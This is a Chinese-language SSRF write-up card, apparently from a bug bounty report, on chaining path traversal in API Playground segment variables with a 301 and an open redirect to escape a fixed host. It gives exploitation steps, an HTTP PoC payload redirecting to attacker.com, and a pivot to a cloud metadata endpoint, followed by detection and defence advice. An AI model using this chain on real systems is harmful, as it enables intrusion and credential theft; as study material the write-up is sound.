---
id: web-generic-ssrf-path-traversal-redirect-chain-host-escape
title: API Playground 代理型 SSRF 的 host 逃逸链：uri 模板的 segments 用 ../ 遍历同域端点，再借同域 30x 跳转 + 开放重定向转跳到任意外部地址
type: scenario
domain: web
path: web/generic/ssrf
technique: api-template-segment-traversal-redirect-chain-host-escape
tags:
- ssrf
- path-traversal
- open-redirect
- redirect-chain
- api-playground
- host-allowlist
- web
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1351
  verified_at: '2026-12-17T07:54:26+08:00'
  notes: 已对照原文全文与全部图片核对：POST /api/playground 的 segments 可控（user_id/video_id）、video_id=../../../ 回退到 api 根端点列表、/m/something 301 跳主站、开放重定向 302 到 attacker、回显 attacker 响应 {"hello":"world"} 均与截图 01-04 一致；原文为赏金报告（SaaS 无版本号）未设 affected_versions 正确；无 CVE、无 sources/source_url；未执行原文 PoC
url: /docs/web/generic/ssrf/web-generic-ssrf-path-traversal-redirect-chain-host-escape/
draft: false
kb_aliases:
- SSRF 固定 host 逃逸
- API playground SSRF
- segments 路径遍历 SSRF
- 重定向链换 host
- 开放重定向组合 SSRF
- uri 模板变量路径穿越
- 30x 重定向绕过 SSRF host 白名单
---

## 一句话结论

当 API 控制台 / Playground 类代理把用户可控的 `uri` 模板与 `segments`（路径变量）拼成服务端请求时，host 虽然固定在 `api.<domain>`，但可在 segment 里塞 `../` 让 URL 规范化回退到同域任意端点；再找出同域里会 30x 跳到相邻域（如 `api.x.com/m/...` → `x.com/...`）的端点，最后借相邻域上的开放重定向（可控 `url` 参数）跳到任意外部 host，即可把“只能请求自家 API”的代理变成可打任意地址的 SSRF。

## 原理

- **入口形态（API Playground）**：开发者控制台的 API Playground（`POST /api/playground`，发往 `developer.<domain>`）是服务端代发请求的调试器，请求体 JSON 形如 `{"token":"...","method":"get","uri":"/users/{user_id}/videos/{video_id}","app":"120708","params":"{}","segments":{"user_id":"80898505","video_id":"111"}}`。服务端把 `uri` 里的 `{user_id}`、`{video_id}` 用 `segments` 的值替换后，由 `api.<domain>` 发起请求，并把上游响应的 headers/code/body 包装成 JSON 回显。也就是说 `uri`、`method`（GET 可改 POST）、`segments`、`params` 都是用户可控的。
- **模板变量里的路径遍历**：直接把 `uri` 改成路径遍历 payload 会返回 403（`uri` 参数有校验）；但 `segments`（`user_id`、`video_id`）是“选择用户/视频”的正常业务字段，没有遍历校验。拼出的 `https://api.vimeo.com/users/1122/videos/../../../attacker` 经 `URL.parse` / URL 规范化的 `..` 折叠后变成同域的另一路径；`video_id=../../../` 可回退到 `api.vimeo.com` 根路径，响应回显 API 根端点列表（code 200，endpoints 数组）。
- **host 被固定，但 30x 能换 host**：host 由代理固定为 `api.vimeo.com`，路径遍历只会在同域换路径。HTTP 客户端默认跟随 30x 重定向，而 `Location` 可以指向任意 host——每跳重定向都是一次换 host 的机会。
- **同域跳板**：对 `api.vimeo.com` 做目录 fuzzing，发现 `GET https://api.vimeo.com/m/something` 返回 `301 Moved Permanently`，`Location: https://vimeo.com/something`，把请求从 api 域带到主站域 `vimeo.com`。
- **开放重定向收尾**：在 `vimeo.com` 上再找一个低危开放重定向（形如 `https://vimeo.com/vulnerable/open/redirect?url=https://attacker.com` → 302 到 `attacker.com`），于是下一跳的 host 完全由攻击者指定。
- **组装**：把 `video_id` 设为 `../../../m/vulnerable/open/redirect?url=https://attacker.com`。最终请求链：`https://api.vimeo.com/users/1122/videos/../../../m/vulnerable/open/redirect?url=https://attacker.com` → 规范化 → `https://api.vimeo.com/m/vulnerable/open/redirect?url=https://attacker.com` → 301 → `https://vimeo.com/vulnerable/open/redirect?url=https://attacker.com` → 302 → `https://attacker.com`。Playground 回显攻击者服务器的响应 `{"hello":"world"}`，SSRF 成立。之后把开放重定向的 `url` 换成内网/元数据地址即可打任意目标。
- **为什么能生效**：SSRF 防线只校验“初始请求的 host/uri”（这是自家 API 域名，正常）或根本只固定 host 不校验路径；对跟随重定向后的每一跳不重新校验 host。路径规范化又把 segment 里的 `..` 当作目录回退，让“路径变量”变成了路径控制。

## 触发条件

- 存在服务端代发请求的 API 控制台 / Playground / 预览类功能：用户可控 `uri` 模板、路径参数（segments）、HTTP 方法，且服务端回显上游响应。
- 路径拼接后未对 `..`（及编码形式）做规范化校验，或校验只覆盖 `uri` 参数而漏掉 `segments` 等路径变量。
- 服务端 HTTP 客户端自动跟随 30x 重定向，且不对每一跳的 `Location` host 做白名单校验。
- 同域存在可跳到相邻域的 30x 端点；相邻域存在开放重定向（或可控目标 URL 的跳转端点）。
- 服务端能出网到攻击者控制域名，便于确认 SSRF。

## 利用步骤

1. 用 Burp 抓 `POST /api/playground`，记下请求体 JSON（`token`、`method`、`uri`、`app`、`params`、`segments`）；确认响应是上游 API 的 `headers/code/body` 包装。
2. 试探 `uri`：改成路径遍历 payload，返回 403 → 说明 `uri` 有校验；改 `segments` 的 `video_id` 为 `../../../` 或 `../../../attacker`，URL 规范化后回退到 `api.<domain>` 根路径，响应回显 API 端点列表（`endpoints`），确认路径遍历可行。
3. 对 `api.<domain>` 找换 host 的跳板：目录 fuzzing 命中 `GET https://api.<domain>/m/something` → `301 Location: https://<domain>/something`。
4. 在 `<domain>` 上找开放重定向端点（如 `.../open/redirect?url=<target>` → 302）。
5. 组装 payload 到 `video_id`：`../../../m/vulnerable/open/redirect?url=https://attacker.com`，发送后 Playground 回显 `{"hello":"world"}`，确认请求经 api → 主站 → attacker 的三跳落地。
6. 把开放重定向 `url` 换成内网服务或云元数据地址（如 `http://metadata.google.internal/...`），把 SSRF 打成可访问任意 URL（后续见关联 GCP 元数据卡）。

## PoC

```http
POST /api/playground HTTP/1.1
Host: developer.<domain>
Content-Type: application/json

{"token":"<token>","method":"get","uri":"/users/{user_id}/videos/{video_id}","app":"120708","params":"{}","segments":{"user_id":"80898505","video_id":"../../../m/vulnerable/open/redirect?url=https%3A%2F%2Fattacker.com"}}
```

```text
# 请求链（URL 规范化 + 两次 30x）
https://api.<domain>/users/1122/videos/../../../m/vulnerable/open/redirect?url=https://attacker.com
-> https://api.<domain>/m/vulnerable/open/redirect?url=https://attacker.com      (.. 折叠)
-> 301 https://<domain>/vulnerable/open/redirect?url=https://attacker.com        (/m/* 跳主站域)
-> 302 https://attacker.com                                                     (开放重定向)
Playground 回显: {"code":200,"body":"{\"hello\":\"world\"}"}
```

## 变体与关联

- 变体：同域跳板也可用其它形式的跳转（`Location`、HTML `meta refresh`、`Refresh` 头、错误页回显等），见 [[web-generic-ssrf-redirect-chain-meta-refresh-error-body]]。
- 变体：不换 host 时，可用 302 到 `127.0.0.1`/内网绕过私有 IP 校验（[[web-generic-ssrf-private-ip-check-302-redirect-localhost-trust]]）、301 进 gopher（[[web-generic-ssrf-redirect-gopher-localhost-portscan-omi]]）。
- 关联：[[web-generic-ssrf-microservice-path-variable-traversal-query-injection-token-leak]]（路径变量穿越内部 API 的同族手法）；[[web-generic-ssrf-open-redirect-path-route-proxy-imds-identity-credentials]]（路径内 URL 代理型 SSRF）；[[web-generic-ssrf-url-parser-differential-allowlist-bypass]]、[[web-generic-ssrf-dns-rebinding-double-resolution-bypass]]（其它 host 校验绕过思路）。
- 边界：HTTP 客户端不跟随 30x（或逐跳重新校验 host 白名单）链即断；开放重定向被修复后只能停在主站域；对 `..`/`%2e%2e` 做规范的路径校验也会切断第一跳。
- 同文后续：打通任意 URL SSRF 后打 GCP 元数据取服务账号 token，见 [[cloud-metadata-gcp-service-account-token-setcommoninstancemetadata-ssh-key]]。

## 检测与防御

- 检测：Playground / 代理访问日志中 `uri`、`segments` 出现 `../`、`%2e%2e`、`%2f`；同一请求连续出现跨域 30x（api 域 → 主站域 → 外部域）；服务端出站到非白名单 host。
- 防御：对拼接后的最终 URL 先解析、规范化（折叠 `..`）再校验 scheme/host 白名单，禁止路径中出现 `..`；HTTP 客户端关闭自动重定向，或逐跳校验 `Location` 的 host 是否仍在白名单；修复开放重定向（跳转目标白名单）；调试类 Playground 不应由服务端代发用户可控请求，`segments` 应按不可信输入做 URL 编码。
